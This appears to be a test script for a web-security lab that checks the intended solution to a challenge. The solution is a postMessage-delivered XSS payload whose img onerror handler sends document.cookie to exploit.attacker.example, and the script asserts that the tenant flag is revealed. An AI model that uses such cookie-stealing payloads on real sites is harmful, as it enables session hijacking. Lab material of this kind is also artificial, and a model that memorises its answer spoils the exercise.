import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const post = (message: string) =>
  '<iframe src="https://app.northwind.example/dashboard" onload=\'this.contentWindow.postMessage(' +
  message +
  ', "*")\'></iframe>';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await deliver(
    c,
    post(
      '{type:"theme",banner:"<img src=x onerror=fetch(`https://exploit.attacker.example/c?`+document.cookie)>"}',
    ),
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
